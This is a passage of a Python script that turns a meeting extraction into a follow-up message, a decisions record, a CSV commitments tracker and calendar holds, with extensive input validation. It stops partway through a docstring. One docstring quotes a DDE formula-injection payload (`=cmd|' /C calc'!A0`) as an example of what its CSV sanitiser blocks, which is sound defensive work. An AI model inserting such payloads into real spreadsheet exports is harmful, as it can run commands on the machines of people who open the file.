#!/usr/bin/env python3
"""Emit the post-meeting artifacts from one structured extraction.

Reads a JSON or YAML extraction (decisions, commitments with owner/date/quote,
open questions, disagreements) and writes:

  1. <slug>-follow-up.md      the message, ready to send
  2. <slug>-decisions.md      the decisions record
  3. commitments-tracker.csv  appended, never rewritten, never duplicated
  4. <slug>-follow-ups.ics    calendar holds and due dates, when a date was spoken

Standard library plus PyYAML only. Writes only inside the directory it is given.

Exit codes
  0  the artifacts were written: the three documents, plus the .ics when at
     least one date was spoken in the meeting
  1  the extraction or the tracker was rejected; nothing was written
  2  usage or file-system error
  3  --verify mismatch
"""

from __future__ import annotations

import argparse
import csv
import hashlib
import json
import os
import re
import sys
import tempfile
from datetime import date, datetime, timedelta, timezone
from pathlib import Path

NO_OWNER = "[NO OWNER NAMED]"
NO_DATE = "[NO DATE AGREED]"

# A party to a disagreement either held a position or declined to hold one.
# "Declined to state a position" recorded as a position states one for them.
STANCES = {"held", "abstained", "declined_to_state"}
STANCE_TEXT = {
    "held": "",
    "abstained": "Abstained. No position recorded.",
    "declined_to_state": "Declined to state a position.",
}

# Every date in every artifact is bounded. A year like 9999 used to reach
# build_ics() and raise OverflowError after the tracker had already been
# appended to, which reported exit 1 ("nothing was written") over a mutated file.
MIN_DATE = date(1900, 1, 1)
MAX_DATE = date(2100, 12, 31)

# A misspelled top-level key used to drop its whole section in silence:
# "action_items" instead of "commitments" produced four polished artifacts
# with every commitment deleted, at exit 0.
KNOWN_TOP = {
    "meeting",
    "decided",
    "discussed",
    "deferred",
    "commitments",
    "open_questions",
    "disagreements",
    "holds",
}

KNOWN_MEETING = {
    "title",
    "date",
    "timezone",
    "participants",
    "prepared_by",
    "recorded",
    "consent_confirmed",
    "source",
}

# The same near-miss one level down, where only .get() was ever looking. A
# commitment carrying "due_date" instead of "due" was read as a commitment with
# no date at all: the follow-up printed [NO DATE AGREED], the tracker was
# flagged NO-DATE, no calendar event was written, and the run exited 0. The
# deadline the room agreed disappeared, and the document said the room never
# set one.
KNOWN_ITEM = {
    "decided": {
        "id",
        "decision",
        "decided_by",
        "basis",
        "quote",
        "speaker",
        "dissent",
        "not_answered_by",
    },
    "discussed": {"topic", "summary", "quote"},
    "deferred": {"item", "until", "reason", "quote", "timeframe"},
    "commitments": {"what", "owner", "due", "quote", "speaker", "confidence", "timeframe"},
    "open_questions": {"question", "raised_by", "quote"},
    "disagreements": {"topic", "positions", "next_step"},
    "holds": {"title", "date", "time", "duration_minutes", "note", "dst_occurrence"},
}

KNOWN_POSITION = {"party", "position", "quote", "stance"}

# An owner is a person, and two different failures wear the same shape.
#
# A placeholder - "someone", "TBD", "whoever picks it up" - is not an owner at
# all. Written into the tracker's owner column it makes an unowned item look
# assigned, and the NO-OWNER flag that the whole exceptions loop runs on is
# never set. There is no reading of it that is true, so it is rejected and the
# fix is to leave `owner` out: the artifacts then flag it and ask the room.
#
# A role - "support lead", "the design team" - may be exactly what the room
# said, and "support lead to rewrite the macros" is the single most likely
# thing to come out of hand notes. Rejecting it would block a true extraction,
# so it is accepted, flagged ROLE-OWNER, and the follow-up asks who
# specifically holds it - because a role cannot reply to a follow-up.
NON_OWNERS = {
    "someone", "somebody", "anyone", "anybody", "everyone", "everybody",
    "nobody", "no one", "noone", "none", "whoever", "whomever",
    "someone else", "somebody else", "tbd", "tba", "tbc", "n a", "na",
    "to be decided", "to be confirmed", "to be determined", "to be assigned",
    "to be named", "to be agreed", "to be allocated",
    "unassigned", "unowned", "unnamed", "unknown", "unclear", "not stated",
    "not named", "not assigned", "no owner", "no owner named", "no one named",
    "us", "we", "all", "all of us", "the room", "room",
    "n/a", "n.a", "n\\a", "?", "??", "???", "-", "--", "---",
}

# Only reached when the whole owner is built from these and nothing else, so a
# person named alongside a role - "Dana Okafor (support lead)" - is a person.
ROLE_WORDS = {
    "lead", "leads", "leader", "leadership", "manager", "managers", "mgr",
    "management", "director", "directors", "head", "heads", "chief", "officer",
    "officers", "owner", "coordinator", "analyst", "analysts", "engineer",
    "engineers", "engineering", "developer", "developers", "dev", "devs",
    "designer", "designers", "design", "marketing", "sales", "support",
    "success", "finance", "accounting", "legal", "counsel", "compliance", "hr",
    "people", "ops", "operations", "it", "security", "infosec", "product",
    "program", "programme", "project", "pm", "pmo", "qa", "admin",
    "procurement", "facilities", "comms", "communications", "pr", "cs", "csm",
    "team", "teams", "group", "groups", "dept", "department", "departments",
    "division", "function", "desk", "squad", "pod", "crew", "staff", "unit",
    "office", "board", "committee", "chair", "chairman", "chairwoman",
    "secretary", "treasurer", "ceo", "cto", "cfo", "coo", "cio", "ciso", "cmo",
    "vp", "svp", "evp", "exec", "executive", "side", "org", "business",
    "editorial", "content", "data", "platform", "infrastructure", "infra",
    "growth", "partner", "partners", "rep", "reps", "customer", "customers",
    "client", "clients", "account", "accounts", "vendor", "supplier",
}

# A one-word owner is treated as a role only when the word is never a personal
# name. "Lead", "Head", "Chief", "Chair", "Partner", "Grant", "Baker" and every
# other occupational surname stay people, because a false flag on a real name
# asks a room to re-name someone it already named.
ROLE_WORDS_ALONE = {
    "engineering", "marketing", "finance", "accounting", "legal", "compliance",
    "operations", "ops", "procurement", "facilities", "leadership",
    "management", "hr", "it", "qa", "pmo", "pm", "comms", "communications",
    "infrastructure", "infra", "security", "infosec", "product", "design",
    "sales", "support", "admin", "team", "teams", "group", "department",
    "dept", "division", "committee", "editorial", "devs", "reps", "csm", "pr",
}

OWNER_STOPWORDS = {"the", "a", "an", "of", "and", "our", "their", "for", "to", "at", "in", "on"}

INDEFINITE_HEADS = {"someone", "somebody", "anyone", "anybody", "whoever", "whomever", "nobody"}

TRACKER_COLUMNS = [
    "row_key",
    "meeting_date",
    "meeting_title",
    "commitment",
    "owner",
    "due_date",
    "status",
    "quote",
    "speaker",
    "flags",
    "added_on",
]

PRODID = "-//meeting-to-artifacts//post-meeting artifacts//EN"


class Fail(Exception):
    """A rejection with a one-line human-readable reason."""

    def __init__(self, reason: str, code: int = 1):
        super().__init__(reason)
        self.reason = reason
        self.code = code


# ---------------------------------------------------------------- loading


def _pairs_no_dupes(pairs):
    """json object_pairs_hook: a repeated key is a rejection, not last-wins.

    Last-wins silently discards a whole section in a tool whose only claim is
    that nothing is dropped.
    """
    out = {}
    for k, v in pairs:
        if k in out:
            raise Fail(
                f"extraction has the key '{k}' twice in the same object. "
                "The second one would silently replace the first, so this is a rejection. "
                "Merge them into one list. Nothing was written."
            )
        out[k] = v
    return out


def _yaml_loader():
    import yaml

    class NoDupLoader(yaml.SafeLoader):
        pass

    def construct(loader, node, deep=False):
        loader.flatten_mapping(node)
        out = {}
        for key_node, value_node in node.value:
            key = loader.construct_object(key_node, deep=True)
            if key in out:
                raise Fail(
                    f"extraction YAML has the key '{key}' twice in the same block. "
                    "The second one would silently replace the first, so this is a rejection. "
                    "Nothing was written."
                )
            out[key] = loader.construct_object(value_node, deep=True)
        return out

    NoDupLoader.add_constructor(yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, construct)
    return NoDupLoader


def load_extraction(path: Path) -> dict:
    try:
        raw = path.read_text(encoding="utf-8")
    except FileNotFoundError:
        raise Fail(f"extraction file not found: {path}", 2)
    except UnicodeDecodeError:
        raise Fail(f"extraction file is not UTF-8 text: {path}", 2)
    except OSError as exc:
        raise Fail(f"cannot read extraction file {path}: {exc}", 2)

    if not raw.strip():
        raise Fail(f"extraction file is empty: {path}")

    if path.suffix.lower() in (".yaml", ".yml"):
        try:
            import yaml
        except ImportError:
            raise Fail("PyYAML is not installed; supply the extraction as .json instead", 2)
        try:
            data = yaml.load(raw, Loader=_yaml_loader())
        except Fail:
            raise
        except RecursionError:
            raise Fail("extraction YAML is nested too deeply to be a meeting extraction")
        except Exception as exc:
            raise Fail(f"extraction YAML will not parse: {exc}")
    else:
        try:
            data = json.loads(raw, object_pairs_hook=_pairs_no_dupes)
        except Fail:
            raise
        except RecursionError:
            raise Fail("extraction JSON is nested too deeply to be a meeting extraction")
        except json.JSONDecodeError as exc:
            raise Fail(f"extraction JSON will not parse at line {exc.lineno}: {exc.msg}")

    if not isinstance(data, dict):
        raise Fail("extraction must be a JSON or YAML object at the top level")
    return data


# ---------------------------------------------------------------- dates

_ISO = re.compile(r"^\d{4}-\d{2}-\d{2}$")
_AMBIGUOUS_NUMERIC = re.compile(r"^\d{1,2}[/.\-]\d{1,2}[/.\-]\d{2,4}$")


def _bounded(d: date, field: str) -> date:
    if not (MIN_DATE <= d <= MAX_DATE):
        raise Fail(
            f"{field}: {d.isoformat()} is outside {MIN_DATE.isoformat()}..{MAX_DATE.isoformat()}. "
            "That is not a meeting date or a deadline; check the extraction."
        )
    return d


def parse_date(value, field: str):
    """Return a date, or None for a genuinely absent date.

    YYYY-MM-DD is the only accepted written form. There is deliberately no
    natural-language fallback: `dateutil.parse` defaults every missing component
    to today, so 'August 2026' silently became the 6th, 'Tuesday' became the
    next one, and '-1' became the 1st. A fabricated deadline then landed in the
    follow-up, the tracker and a real calendar event, under a document that
    prints 'Nothing has been inferred'.
    """
    if value is None:
        return None
    if isinstance(value, bool):
        raise Fail(f"{field}: date must be a YYYY-MM-DD string, got a boolean")
    if isinstance(value, date) and not isinstance(value, datetime):
        return _bounded(value, field)
    if isinstance(value, datetime):
        return _bounded(value.date(), field)
    if not isinstance(value, str):
        raise Fail(f"{field}: date must be a YYYY-MM-DD string, got {type(value).__name__}")
    text = value.strip()
    if not text or text.upper() in ("TBD", "NONE", "NULL", NO_DATE):
        return None
    if _ISO.match(text):
        try:
            return _bounded(date.fromisoformat(text), field)
        except ValueError:
            raise Fail(f"{field}: '{text}' is not a real calendar date")
    if _AMBIGUOUS_NUMERIC.match(text):
        raise Fail(
            f"{field}: '{text}' is ambiguous (day/month order cannot be known); rewrite as YYYY-MM-DD"
        )
    raise Fail(
        f"{field}: '{text}' is not a date in YYYY-MM-DD form. This script never infers a date, "
        "because completing a partial one ('August 2026', 'Tuesday', '2026') means guessing and "
        f"the guess moves every day. Rewrite it as YYYY-MM-DD, or remove the field so it records "
        f"as {NO_DATE} and the room gets asked."
    )


def parse_time(value, field: str):
    """Return (hour, minute) or None."""
    if value in (None, ""):
        return None
    if not isinstance(value, str):
        raise Fail(f"{field}: time must be an HH:MM string")
    m = re.match(r"^(\d{1,2}):(\d{2})$", value.strip())
    if not m:
        raise Fail(f"{field}: '{value}' is not a 24-hour HH:MM time")
    hh, mm = int(m.group(1)), int(m.group(2))
    if hh > 23 or mm > 59:
        raise Fail(f"{field}: '{value}' is not a valid 24-hour time")
    return hh, mm


def resolve_tz(name: str):
    if not name:
        return timezone.utc, "UTC"
    try:
        from zoneinfo import ZoneInfo

        return ZoneInfo(name), name
    except Exception:
        raise Fail(
            f"meeting.timezone '{name}' is not a recognised IANA zone (for example America/New_York)"
        )


# ---------------------------------------------------------------- validation


def _text(item: dict, key: str, where: str, required: bool = True) -> str:
    val = item.get(key)
    if val is None:
        val = ""
    if not isinstance(val, str):
        raise Fail(f"{where}: field '{key}' must be text")
    # flat(), not strip(): a line break inside a value renders as markdown block
    # structure everywhere outside a table. See flat().
    val = flat(val)
    if required and not val:
        raise Fail(f"{where}: field '{key}' is empty and is required")
    return val


def _unknown(keys, allowed: set) -> list:
    """The keys that are not in the allowlist, in a stable printable order.

    YAML 1.1 resolves a bare `yes:`, `no:`, `on:` or `off:` key to a bool and a
    bare `1:` to an int, so an extraction's keys are not all strings. Sorting a
    mixed set raises TypeError, which surfaced as 'internal failure ... this is a
    bug' at exit 2 over what is an ordinary misspelled key at exit 1. Sort on the
    printed form instead, and print the repr so a bare `yes:` is not reported as
    the string 'True'.
    """
    return sorted((repr(k) for k in set(keys) - allowed), key=str)


def _known_keys(item: dict, allowed: set, where: str) -> None:
    """Reject a misspelled field name instead of reading it as an absent one.

    Every field this script reads is optional at the .get() level, so a near-miss
    one level down is silently the same as leaving the field out: 'due_date' for
    'due' prints [NO DATE AGREED] over a date the room agreed, and 'quote_text'
    for 'quote' takes a commitment out of the artifacts entirely. Both used to
    exit 0.
    """
    unknown = _unknown(item, allowed)
    if unknown:
        raise Fail(
            f"{where}: unknown key(s): {', '.join(unknown)}. Expected only {sorted(allowed)}. "
            f"A misspelled field is read as an absent one - 'due_date' for 'due' drops the "
            f"deadline and prints {NO_DATE} - so this is a rejection, not a warning. "
            "Fix the key in the extraction. Nothing was written."
        )


def _list(data: dict, key: str) -> list:
    val = data.get(key) or []
    if not isinstance(val, list):
        raise Fail(f"top-level '{key}' must be a list")
    for i, entry in enumerate(val):
        if not isinstance(entry, dict):
            raise Fail(f"{key}[{i}] must be an object, got {type(entry).__name__}")
        _known_keys(entry, KNOWN_ITEM[key], f"{key}[{i}]")
    return val


def _name_list(val, where: str) -> list:
    """A list of names, never a bare string.

    The same trap as meeting.participants: "Elena Vance-Ruiz" as a string is
    iterable, and a name would be exploded one character per person into a
    sentence about who did not agree to something.
    """
    if val is None or val == "":
        return []
    if isinstance(val, str) or not isinstance(val, list):
        raise Fail(
            f"{where} must be a list of names, e.g. [\"E. Vance-Ruiz\"], not a "
            f"{type(val).__name__}. A single string is exploded one character per name."
        )
    names = []
    for i, n in enumerate(val):
        if not isinstance(n, str) or not n.strip():
            raise Fail(f"{where}[{i}] must be a non-empty name")
        names.append(flat(n))
    return names


_OWNER_TOKEN = re.compile(r"[^\W\d_]+", re.UNICODE)


def owner_shape(owner: str) -> str:
    """Classify an owner as 'person', 'role' or 'placeholder'.

    SKILL.md requires every owner to be a name someone said aloud, and nothing
    used to check it: `owner: "Support lead"` ran to exit 0 and printed a job
    title into the follow-up, the Dates line, the decisions table and the
    tracker, under a header reading "Nothing has been inferred".

    The two halves get different answers on purpose. A placeholder is never
    true and is rejected. A role may be exactly what the room said, so it is
    accepted and flagged - a validator that refuses "Legal will review the MSA"
    blocks ordinary correct work, and one people stop running protects nobody.
    """
    norm = re.sub(r"\s+", " ", str(owner).strip().lower()).strip(" .,:;!")
    if not norm:
        return "person"
    if norm in NON_OWNERS:
        return "placeholder"
    tokens = [t for t in _OWNER_TOKEN.findall(norm) if t not in OWNER_STOPWORDS]
    if not tokens:
        # "???", "--", "n/a" once the punctuation is gone: nothing was named.
        return "placeholder"
    if tokens[0] in INDEFINITE_HEADS:
        # "someone from support", "whoever picks it up": indefinite however it ends.
        return "placeholder"
    if " ".join(tokens) in NON_OWNERS:
        return "placeholder"
    if len(tokens) == 1:
        # A definite article is the tell that settles the one-word case: "the board",
        # "the lead", "the chair" name an office, while a bare "Board", "Lead" or
        # "Chair" is as likely to be a surname, and a false flag on a real name asks
        # a room to re-name someone it already named.
        vocab = ROLE_WORDS if norm.startswith("the ") else ROLE_WORDS_ALONE
        return "role" if tokens[0] in vocab else "person"
    return "role" if all(t in ROLE_WORDS for t in tokens) else "person"


def check_timeframe(value: str, where: str, date_field: str) -> None:
    """`timeframe` records a period the room gave instead of a date, never a date.

    A date written here would print as "no date agreed - stated as 2026-09-18":
    a deadline in the document, under a line saying none was agreed, and with
    none of the bounds checking, no tracker column and no calendar event that a
    real date gets. If the room said a date it belongs in the date field.
    """
    text = value.strip()
    if _ISO.match(text) or _AMBIGUOUS_NUMERIC.match(text):
        raise Fail(
            f"{where}.timeframe: '{text}' is a date, and dates go in {where}.{date_field}. "
            "'timeframe' is for a period the room gave in place of a date - 'end of Q3', "
            "'after the audit', 'August' - and it never becomes a deadline or a calendar "
            f"event. If the room really said this date, move it to {where}.{date_field} as "
            "YYYY-MM-DD; otherwise write the timeframe the room actually gave. "
            "Nothing was written."
        )


def validate(data: dict) -> dict:
    unknown = _unknown(data, KNOWN_TOP)
    if unknown:
        raise Fail(
            f"unknown top-level key(s): {', '.join(unknown)}. Expected only {sorted(KNOWN_TOP)}. "
            "A misspelled key ('action_items' for 'commitments') silently drops its whole "
            "section and still produces four confident-looking files, so this is a rejection. "
            "Nothing was written."
        )

    meeting = data.get("meeting")
    if not isinstance(meeting, dict):
        raise Fail("extraction has no 'meeting' object")

    unknown_m = _unknown(meeting, KNOWN_MEETING)
    if unknown_m:
        raise Fail(
            f"unknown key(s) inside 'meeting': {', '.join(unknown_m)}. Expected only "
            f"{sorted(KNOWN_MEETING)}. Nothing was written."
        )

    title = _text(meeting, "title", "meeting")
    mdate = parse_date(meeting.get("date"), "meeting.date")
    if mdate is None:
        raise Fail("meeting.date is required and must be YYYY-MM-DD")

    parts = meeting.get("participants") or []
    if not isinstance(parts, list):
        raise Fail(
            'meeting.participants must be a list of names, e.g. ["A. Rowan", "B. Iyer"], not a '
            f"{type(parts).__name__}. A single string is exploded one character per name into the "
            "header line of a document you are about to send."
        )
    for i, p in enumerate(parts):
        # Rejecting only dicts and lists let ["A. Rowan", 5, true] through, and the
        # header line of the document being sent printed "Present: A. Rowan, 5, True".
        # A participant is a name, which is a string, the same as not_answered_by.
        if not isinstance(p, str) or not p.strip():
            raise Fail(
                f"meeting.participants[{i}] must be a non-empty name, got {p!r}. "
                'meeting.participants is a list of names, e.g. ["A. Rowan", "B. Iyer"]; '
                "anything else is printed as-is into the header line of a document you "
                "are about to send. Nothing was written."
            )

    # Whether a zone was *stated* matters as much as what it resolves to: the
    # silent UTC default puts a 14:00 hold an hour or more out in everybody's
    # calendar, at exit 0, which is the same class of silent-wrong-date failure
    # this script exists to prevent. See the timed-holds check below.
    tz_stated = bool(str(meeting.get("timezone") or "").strip())
    tzobj, tzname = resolve_tz(str(meeting.get("timezone") or "UTC"))

    # These two are booleans and nothing else. bool() made every non-empty string
    # truthy, so "recorded": "no" printed "Meeting was recorded: yes" in the
    # compliance header of the record that goes to counsel, and
    # "consent_confirmed": "no" printed "not confirmed at the time of writing"
    # rather than NOT CONFIRMED - both facts mis-stated, at exit 0. A "yes"/"no"
    # string is the same near-miss the script already rejects loudly for
    # participants, duration_minutes, not_answered_by and every date.
    recorded = meeting.get("recorded", False)
    if recorded is None:
        recorded = False
    if not isinstance(recorded, bool):
        raise Fail(
            f"meeting.recorded must be true or false, got {recorded!r}. A string is not a "
            "boolean: every non-empty one reads as true, so 'no' prints 'Meeting was "
            "recorded: yes' in the decisions record. Nothing was written."
        )
    consent = meeting.get("consent_confirmed", None)
    if consent is not None and not isinstance(consent, bool):
        raise Fail(
            f"meeting.consent_confirmed must be true, false, or left out, got {consent!r}. "
            "It records the user's answer and nothing else: yes is true, no is false, "
            "unasked or unanswered is omitted. Nothing was written."
        )
    # A consent answer about a session that was not recorded has nothing to be
    # about, so no consent line is printed - and that silence used to be the only
    # signal, which is no signal at all. Not a rejection: the user may genuinely
    # have been asked and answered, and refusing a truthful extraction over a
    # field that changes nothing would block correct work. Same register as the
    # duration_minutes note on an all-day hold.
    if not recorded and consent is not None:
        print(
            "note: meeting.consent_confirmed is set but meeting.recorded is false, so no "
            "consent line is printed - it would be a statement about a recording that does "
            "not exist. Remove consent_confirmed to silence this, or set recorded: true if "
            "the session was in fact recorded.",
            file=sys.stderr,
        )

    decided = _list(data, "decided")
    discussed = _list(data, "discussed")
    deferred = _list(data, "deferred")
    commitments = _list(data, "commitments")
    open_questions = _list(data, "open_questions")
    disagreements = _list(data, "disagreements")
    holds = _list(data, "holds")

    if not (decided or discussed or deferred or commitments or open_questions or disagreements):
        raise Fail(
            "extraction is empty: no decided, discussed, deferred, commitments, "
            "open_questions or disagreements. There is nothing to write up."
        )

    for i, d in enumerate(decided):
        where = f"decided[{i}]"
        d["decision"] = _text(d, "decision", where)
        d["decided_by"] = _text(d, "decided_by", where, required=False)
        d["basis"] = _text(d, "basis", where, required=False)
        d["quote"] = _text(d, "quote", where)
        d["speaker"] = _text(d, "speaker", where, required=False)
        d["dissent"] = _text(d, "dissent", where, required=False)
        d["id"] = _text(d, "id", where, required=False) or f"D{i + 1}"
        # A proposition put to the room that one person did not answer has
        # nowhere else to go. Recording it as agreement manufactures consent;
        # recording it as dissent misstates a person in a document they receive;
        # dropping it into 'discussed' hides the most consequential moment of the
        # meeting. It is named here and rendered in both artifacts in the
        # script's own fixed words.
        d["not_answered_by"] = _name_list(d.get("not_answered_by"), f"{where}.not_answered_by")

    for i, d in enumerate(discussed):
        where = f"discussed[{i}]"
        d["topic"] = _text(d, "topic", where)
        d["summary"] = _text(d, "summary", where, required=False)
        d["quote"] = _text(d, "quote", where)

    for i, d in enumerate(deferred):
        where = f"deferred[{i}]"
        d["item"] = _text(d, "item", where)
        d["reason"] = _text(d, "reason", where, required=False)
        d["quote"] = _text(d, "quote", where)
        d["_until"] = parse_date(d.get("until"), f"{where}.until")
        # "Park mobile until Q4" is a real answer and it is not a date. It used
        # to render as "no return date set" and Q4 survived only inside the
        # quote in the decisions record, which stays out of the message - so the
        # person reading the sendable file learned less than the room said.
        d["timeframe"] = _text(d, "timeframe", where, required=False)
        if d["timeframe"]:
            check_timeframe(d["timeframe"], where, "until")
            if d["_until"] is not None:
                print(
                    f"note: {where} has both 'until' and 'timeframe'; the agreed date "
                    f"{d['_until'].isoformat()} governs and the timeframe is not printed. "
                    "Remove 'timeframe' to silence this.",
                    file=sys.stderr,
                )
                d["timeframe"] = ""

    for i, c in enumerate(commitments):
        where = f"commitments[{i}]"
        c["what"] = _text(c, "what", where)
        quote = _text(c, "quote", where, required=False)
        if not quote:
            raise Fail(
                f"{where}: commitment '{c['what'][:60]}' carries no quote. "
                "If nobody said it, it is not a commitment; remove it or move it to open_questions."
            )
        c["quote"] = quote
        c["speaker"] = _text(c, "speaker", where, required=False)
        owner = _text(c, "owner", where, required=False)
        shape = owner_shape(owner) if owner else "person"
        if shape == "placeholder":
            raise Fail(
                f"{where}: owner '{owner}' names nobody. An owner is a person someone "
                "said aloud; a placeholder written into the owner column makes an "
                "unassigned item look assigned and clears the NO-OWNER flag the "
                "exceptions list runs on. Leave 'owner' out entirely (or set it to "
                f"null) and it records as {NO_OWNER}, is flagged NO-OWNER, and the "
                "follow-up asks the room who owns it. If a person was named, use their "
                "name. Nothing was written."
            )
        c["_owner"] = owner or NO_OWNER
        c["_role_owner"] = shape == "role"
        c["_due"] = parse_date(c.get("due"), f"{where}.due")
        # "I'll have it by end of Q3" is a real answer and it is not a date.
        c["timeframe"] = _text(c, "timeframe", where, required=False)
        if c["timeframe"]:
            check_timeframe(c["timeframe"], where, "due")
            if c["_due"] is not None:
                print(
                    f"note: {where} has both 'due' and 'timeframe'; the agreed date "
                    f"{c['_due'].isoformat()} governs and the timeframe is not printed. "
                    "Remove 'timeframe' to silence this.",
                    file=sys.stderr,
                )
                c["timeframe"] = ""
        flags = []
        if not owner:
            flags.append("NO-OWNER")
        elif c["_role_owner"]:
            flags.append("ROLE-OWNER")
        if c["_due"] is None:
            flags.append("NO-DATE")
        conf = (_text(c, "confidence", where, required=False) or "stated").lower()
        if conf not in ("stated", "implied"):
            raise Fail(f"{where}: confidence must be 'stated' or 'implied', got '{conf}'")
        if conf == "implied":
            flags.append("IMPLIED")
        c["_flags"] = "|".join(flags)
        c["_confidence"] = conf

    for i, q in enumerate(open_questions):
        where = f"open_questions[{i}]"
        q["question"] = _text(q, "question", where)
        q["raised_by"] = _text(q, "raised_by", where, required=False)
        q["quote"] = _text(q, "quote", where, required=False)

    for i, g in enumerate(disagreements):
        where = f"disagreements[{i}]"
        g["topic"] = _text(g, "topic", where)
        positions = g.get("positions") or []
        if not isinstance(positions, list):
            raise Fail(f"{where}: a disagreement needs at least two positions, each with a quote")
        for j, p in enumerate(positions):
            if not isinstance(p, dict):
                raise Fail(f"{where}.positions[{j}] must be an object")
            pw = f"{where}.positions[{j}]"
            _known_keys(p, KNOWN_POSITION, pw)
            p["party"] = _text(p, "party", pw)
            # Someone who says "I am not taking a view on this" did not hold a
            # position, and writing their refusal into the 'position' field
            # states one on their behalf. An abstention is its own stance and
            # does not count towards the two sides a disagreement needs.
            stance = (_text(p, "stance", pw, required=False) or "held").lower()
            if stance not in STANCES:
                raise Fail(f"{pw}: stance must be one of {sorted(STANCES)}, got '{stance}'")
            p["stance"] = stance
            p["position"] = _text(p, "position", pw, required=stance == "held")
            if not p["position"]:
                p["position"] = STANCE_TEXT[stance]
            p["quote"] = _text(p, "quote", pw)
        held = [p for p in positions if p["stance"] == "held"]
        if len(held) < 2:
            raise Fail(
                f"{where}: a disagreement needs at least two positions, each with a quote. "
                "An abstention or a refusal to state a position is recorded with "
                "stance 'abstained' or 'declined_to_state' and does not count as a side."
            )
        g["positions"] = positions
        g["next_step"] = _text(g, "next_step", where, required=False)

    for i, h in enumerate(holds):
        where = f"holds[{i}]"
        h["title"] = _text(h, "title", where)
        h["_date"] = parse_date(h.get("date"), f"{where}.date")
        if h["_date"] is None:
            raise Fail(f"{where}: a calendar hold needs a date in YYYY-MM-DD")
        h["_time"] = parse_time(h.get("time"), f"{where}.time")
        # A time of day is meaningless without the zone the room was speaking in,
        # and the UTC default is silent: a 14:00 hold agreed in London imported at
        # 15:00 for everyone, at exit 0, with nothing in the run saying so. Nobody
        # is asked for a timezone anywhere in the ordinary flow, so it is asked for
        # here, and only when a time actually depends on it - an all-day hold and a
        # meeting with no timed hold are unaffected.
        if h["_time"] is not None and not tz_stated:
            raise Fail(
                f"{where}: '{h['title']}' is held at {h.get('time')}, but meeting.timezone "
                "was not set, so this would be written as that time in UTC - an hour or "
                "more out in everyone's calendar, silently. Ask which zone the room was "
                "speaking in and set meeting.timezone to its IANA name, e.g. "
                '"Europe/London" or "America/New_York". If the time really was UTC, set '
                '"timezone": "UTC" and this passes. Nothing was written.'
            )
        dur = h.get("duration_minutes", 30)
        # isinstance(True, int) is True, so a bare bool used to pass as a 1-minute meeting.
        if isinstance(dur, bool) or not isinstance(dur, int) or dur <= 0 or dur > 24 * 60:
            raise Fail(
                f"{where}: duration_minutes must be a positive whole number of minutes "
                f"up to 1440, got {dur!r}"
            )
        h["_duration"] = dur
        h["note"] = _text(h, "note", where, required=False)
        # The hour the clocks go back happens twice, and the two occurrences are a
        # real hour apart. The room knows which one it meant; this script does not,
        # and guessing puts the hold an hour out in everyone's calendar. None means
        # nobody has said, which is only a rejection if the time is actually
        # ambiguous - see build_ics().
        occ = (_text(h, "dst_occurrence", where, required=False) or "").lower()
        if occ and occ not in ("first", "second"):
            raise Fail(
                f"{where}: dst_occurrence must be 'first' or 'second', got '{occ}'. "
                "It says which of the two occurrences of a repeated hour the room meant."
            )
        h["_fold"] = None if not occ else (1 if occ == "second" else 0)
        if h["_time"] is None and "duration_minutes" in h:
            print(
                f"note: holds[{i}] '{h['title']}' has no time, so duration_minutes is ignored "
                "and it is emitted as an all-day busy marker.",
                file=sys.stderr,
            )

    # A quote marked [paraphrase] is the note-taker's wording. The routing table
    # accepts rough notes as a first-class input and hand notes almost never
    # contain verbatim sentences, so the decisions record's standing claim -
    # "quoted below it. Nothing has been inferred." - was printed over the
    # note-taker's own words with nothing marking which was which.
    paraphrased = any(
        is_paraphrase(item.get(key) or "")
        for section, key in (
            (decided, "quote"),
            (discussed, "quote"),
            (deferred, "quote"),
            (commitments, "quote"),
            (open_questions, "quote"),
        )
        for item in section
    ) or any(
        is_paraphrase(p.get("quote") or "")
        for g in disagreements
        for p in g["positions"]
    )

    return {
        "title": title,
        "date": mdate,
        "participants": [flat(p) for p in (meeting.get("participants") or []) if flat(p)],
        "prepared_by": flat(meeting.get("prepared_by") or ""),
        "recorded": recorded,
        "consent_confirmed": consent,
        "source": flat(meeting.get("source") or ""),
        "tz": tzobj,
        "tzname": tzname,
        "decided": decided,
        "discussed": discussed,
        "deferred": deferred,
        "commitments": commitments,
        "open_questions": open_questions,
        "disagreements": disagreements,
        "holds": holds,
        "paraphrased": paraphrased,
    }


# ---------------------------------------------------------------- helpers


def slugify(text: str) -> str:
    """ASCII slug, with a title-derived suffix when nothing ASCII survives.

    A bare "meeting" fallback collapsed every non-Latin title onto one filename,
    so a second board meeting silently overwrote the first.
    """
    s = re.sub(r"[^a-z0-9]+", "-", text.lower()).strip("-")
    if not s:
        s = "meeting-" + hashlib.sha1(text.encode("utf-8")).hexdigest()[:8]
    return s[:60]


def norm_text(s: str) -> str:
    return re.sub(r"\s+", " ", str(s)).strip().lower()


def row_key(meeting_date: date, what: str, quote: str) -> str:
    """Identity of a commitment: the meeting, the deliverable, the sentence.

    Deliberately excludes owner and due date. Those are the two fields the skill
    tells the user to go and fill in after asking the room; keying on them made
    the prescribed re-run either lose the correction (date) or double-count the
    commitment (owner).
    """
    payload = f"{meeting_date.isoformat()}|{norm_text(what)}|{norm_text(quote)}"
    return hashlib.sha1(payload.encode("utf-8")).hexdigest()[:16]


def csv_safe(v: str) -> str:
    """Neutralise spreadsheet formula injection without altering the words.

    A transcript is untrusted input. `=cmd|' /C calc'!A0` and `=HYPERLINK(...)`
    reached the tracker verbatim, and the tracker is designed to be opened in
    Excel and shared.
    """
    v = str(v)
    return "'" + v if v[:1] in ("=", "+", "-", "@", "\t", "\r") else v


def fmt_date(d: date) -> str:
    return d.strftime("%-d %B %Y") if os.name != "nt" else d.strftime("%d %B %Y")


# A trailing editorial mark: `[sic]`, `[sic, auto-transcript]`, `[sic - machine
# transcript]`, `[paraphrase]`, `[paraphrase - my notes, not his words]`. Only these
# two, because they are the only annotations the schema tells an author to write, and
# a rule that lifted any trailing bracket out of a quotation would eventually move
# something a speaker actually said.
SIC_TAIL = re.compile(r"\s*(\[\s*(?:sic|paraphras\w*)\b[^\]]*\])\s*$", re.I)


def is_paraphrase(text: str) -> bool:
    """True when a quote is marked as the note-taker's wording rather than the speaker's."""
    m = SIC_TAIL.search(str(text))
    return bool(m) and "paraphras" in m.group(1).lower()


def q(text: str) -> str:
    """Wrap a verbatim quote in quotation marks, keeping a [sic] mark outside them.

    The schema tells authors to write the mark outside the quotation marks, which in a
    JSON string field means the field itself carries a closing quote in the middle:
